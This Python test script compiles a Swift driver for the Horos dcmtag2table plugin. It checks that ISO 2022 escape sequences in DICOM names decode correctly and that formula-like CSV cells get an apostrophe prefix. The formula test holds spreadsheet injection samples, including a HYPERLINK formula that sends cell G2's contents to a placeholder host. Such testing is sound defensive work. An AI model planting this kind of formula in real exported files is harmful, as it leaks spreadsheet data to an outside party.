#!/usr/bin/env python3
"""The text dcmtag2table writes in the CSV for what the DICOM headers hold.

A value that changes its character set with escape sequences is decoded piece by
piece, back in the first set after each delimiter: the Japanese, Korean and
Chinese examples of the standard come out as text, without a byte of the escape
sequences. Text without them is decoded as a whole with the first set, as before.

A text that a spreadsheet would take for a formula has an apostrophe before it,
in quotes or not; numbers, lists and any other text are written as they are.

The table's own sources are compiled with a small driver, without the application.
"""
from pathlib import Path
import subprocess
import sys
import tempfile

import private_tmpdir  # noqa: F401  - its own TMPDIR for the tools it runs

root = Path(__file__).resolve().parents[1]
SOURCES = root / 'Plugins/BuiltIn/Dcmtag2table/Sources'

DRIVER = r'''
import Foundation

nonisolated(unsafe) var failed = false
func check(_ found: String, _ expected: String, _ what: String) {
    if found != expected { print("FAIL: \(what): \(found.debugDescription), not \(expected.debugDescription)"); failed = true }
}

/// Bytes written as in the standard: the text in Latin-1, ESC as `~`.
func bytes(_ text: String) -> [UInt8] { text.unicodeScalars.map { $0 == "~" ? 0x1B : UInt8($0.value) } }

/// The value of one attribute, of one file with this character set, as the table writes it.
func written(_ value: [UInt8], _ characterSet: String?, vr: String = "PN") throws -> String {
    var values = [UInt32(0x0010_0010): DicomRawValue(vr: vr, bytes: value)]
    if let characterSet { values[DicomHeaderReader.specificCharacterSet] = DicomRawValue(vr: "CS", bytes: Array(characterSet.utf8)) }
    let columns = [TagColumn(keyword: "Value", tag: 0x0010_0010, vr: vr)]
    return TagTable.render(try TagTable.row(path: "/a", values: values, columns: columns).cells)[0]
}

// The examples of PS3.5, annexes H and I.
check(try written(bytes("Yamada^Tarou=~$B;3ED~(B^~$BB@O:~(B=~$B$d$^$@~(B^~$B$?$m$&~(B"), "\\ISO 2022 IR 87"),
      "Yamada^Tarou=山田^太郎=やまだ^たろう", "H.3.1")
check(try written(bytes("\u{D4}\u{CF}\u{C0}\u{DE}^\u{C0}\u{DB}\u{B3}=~$B;3ED~(J^~$BB@O:~(J=~$B$d$^$@~(J^~$B$?$m$&~(J"), "ISO 2022 IR 13\\ISO 2022 IR 87"),
      "ﾔﾏﾀﾞ^ﾀﾛｳ=山田^太郎=やまだ^たろう", "H.3.2")
let gildong = "Hong^Gildong=~$)C\u{FB}\u{F3}^~$)C\u{D1}\u{CE}\u{D4}\u{D7}=~$)C\u{C8}\u{AB}^~$)C\u{B1}\u{E6}\u{B5}\u{BF}"
check(try written(bytes(gildong), "\\ISO 2022 IR 149"), "Hong^Gildong=洪^吉洞=홍^길동", "I.2")
check(try written(bytes(gildong), "ISO 2022 IR 149"), "Hong^Gildong=洪^吉洞=홍^길동", "I.2 with the Korean set first")
let zhang = "Zhang^XiaoDong=~$)A\u{D5}\u{C5}^~$)A\u{D0}\u{A1}\u{B6}\u{AB}="
check(try written(bytes(zhang), "\\ISO 2022 IR 58"), "Zhang^XiaoDong=张^小东=", "Chinese")

// Descriptions: ^ and = are text there, a value separator or a line break is not.
check(try written(bytes("~$)C\u{B0}\u{A1}=\u{B0}\u{A1}^\u{B0}\u{A1}"), "\\ISO 2022 IR 149", vr: "LO"), "가=가^가", "= and ^ in a description")
check(try written(bytes("~$)C\u{B0}\u{A1}\\~$)C\u{B0}\u{A1}\\\u{E9}"), "\\ISO 2022 IR 149", vr: "LO"), "['가', '가', 'é']", "several values")
check(try written(bytes("~$)A\u{D0}\u{A1}\r\n~$)A\u{B6}\u{AB} CT"), "\\ISO 2022 IR 58", vr: "LT"), "小\r\n东 CT", "two lines")
// Two sets beside each other: half-width kana above 0x80, kanji below, and the supplementary kanji.
check(try written(bytes("~)I\u{D4}\u{CF}~$B;3\u{C0}ED~(B x"), "\\ISO 2022 IR 13\\ISO 2022 IR 87", vr: "LO"), "ﾔﾏ山ﾀ田 x", "kana and kanji")
check(try written(bytes("~$(D0!~(B."), "\\ISO 2022 IR 159", vr: "LO"), "丂.", "supplementary kanji")
check(try written(bytes("~-L\u{B8}\u{D2}\u{D0}\u{DD}~-A \u{E9}"), "\\ISO 2022 IR 144\\ISO 2022 IR 100", vr: "LO"), "Иван é", "Cyrillic and Latin")
// Cut short or not of the standard: no value is lost.
check(try written(bytes("~$B;3E"), "\\ISO 2022 IR 87", vr: "LO"), "山E", "half a character at the end")
check(try written(bytes("a~"), nil, vr: "LO"), "a\u{1B}", "an escape alone")
check(try written(bytes("a~%b"), nil, vr: "LO"), "a\u{1B}%b", "an unknown escape sequence")

// Without escape sequences: the first set alone.
for (text, set, encoding) in [("Müller^Jörg=x", "ISO_IR 100", String.Encoding.isoLatin1), ("Müller^Jörg", nil, .isoLatin1),
                              ("王^小東=김\\é", "ISO_IR 192", .utf8), ("王^小东=é", "GB18030", String.Encoding(rawValue: 0x8000_0632)),
                              ("ﾔﾏﾀﾞ^山田", "ISO_IR 13", .shiftJIS)] {
    let expected = text.contains("\\") ? "[" + text.replacingOccurrences(of: "\\", with: ", ") + "]" : text
    check(try written(Array(text.data(using: encoding)!), set), expected, set ?? "no character set")
}

// Formulas. The columns of the CSV are read back from a table with a series number.
func table(_ rows: [(text: String, number: String)]) throws -> String {
    let columns = [TagColumn(keyword: "StudyDescription", tag: 0x0008_1030, vr: "LO"), TagColumn(keyword: "SeriesNumber", tag: 0x0020_0011, vr: "IS")]
    return TagTable.csv(try rows.enumerated().map { index, row in
        try TagTable.row(path: "/\(index)", values: [0x0008_0005: DicomRawValue(vr: "CS", bytes: Array("ISO_IR 192".utf8)),
                                                     0x0008_1030: DicomRawValue(vr: "LO", bytes: Array(row.text.utf8)),
                                                     0x0020_0011: DicomRawValue(vr: "IS", bytes: Array(row.number.utf8))], columns: columns)
    }, columns: columns)
}
check(try table([("=HYPERLINK(\"http://x/?\"&G2;\"open\")", "-1"), ("@SUM(1+1)", "2"), ("+1,5", "+3"), ("-abc", "4"), ("\tx", "5"), ("\rx", "6")]),
      "Filename,StudyDescription,SeriesNumber\n/0,\"'=HYPERLINK(\"\"http://x/?\"\"&G2;\"\"open\"\")\",-1\n/1,'@SUM(1+1),2\n/2,\"'+1,5\",3\n/3,'-abc,4\n/4,'\tx,5\n/5,\"'\rx\",6\n", "formulas")
check(try table([("São João", "-1"), ("=1\\-2", ""), ("a=b", "-2.5"), ("", "3")]),
      "Filename,StudyDescription,SeriesNumber\n/0,São João,-1.0\n/1,\"['=1', '-2']\",\n/2,a=b,-2.5\n/3,,3.0\n", "texts and numbers as they were")
check(try table([("a", "-1"), ("b", "2\\3")]), "Filename,StudyDescription,SeriesNumber\n/0,a,-1\n/1,b,\"[2, 3]\"\n", "a number in a column of texts")

if !failed { print("ok") }
exit(failed ? 1 : 0)
'''
with tempfile.TemporaryDirectory(prefix='horos-dcmtag2table-') as directory:
    folder = Path(directory)
    (folder / 'main.swift').write_text(DRIVER, encoding='utf-8')
    built = subprocess.run(['xcrun', 'swiftc', '-module-name', 'Probe', '-suppress-warnings', '-swift-version', '6',
                            '-module-cache-path', str(folder / 'cache'), str(SOURCES / 'TagTable.swift'), str(SOURCES / 'DicomHeaderReader.swift'),
                            str(folder / 'main.swift'), '-o', str(folder / 'tool')], capture_output=True, text=True)
    if built.returncode != 0:
        print('FAIL: the table does not compile with its driver\n' + built.stderr[-3500:])
        sys.exit(1)
    ran = subprocess.run([str(folder / 'tool')], capture_output=True, text=True, timeout=60)
    if ran.stdout.strip() != 'ok':
        print((ran.stdout + ran.stderr)[-4000:])
        sys.exit(1)
print('PASS: names and descriptions that change their character set are text in the table, and none of them is a formula')
